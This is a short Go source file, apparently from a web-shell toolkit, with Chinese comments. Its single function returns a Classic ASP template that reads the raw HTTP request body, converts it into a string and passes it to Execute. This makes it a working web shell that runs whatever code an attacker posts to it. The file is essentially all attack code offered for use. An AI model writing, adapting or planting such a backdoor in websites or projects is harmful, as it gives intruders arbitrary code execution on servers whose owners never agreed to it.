// cshell.go 保留 Classic ASP 的 NONE_EVAL 模板；.NET 已改为 ASEX 执行器。
package generator

// aspNoneEval 是 NONE_EVAL ASP 模板：BinaryRead + Chr 还原字符串 -> Execute。
func aspNoneEval() string {
	return `<%
  Dim b,s,i,lo
  b = Request.BinaryRead(Request.TotalBytes)
  For i = 1 To LenB(b)
      lo = AscB(MidB(b, i, 1))
      If lo < 0 Then lo = lo + 256
      s = s & Chr(lo)
  Next
  Execute(s)
%>
`
}
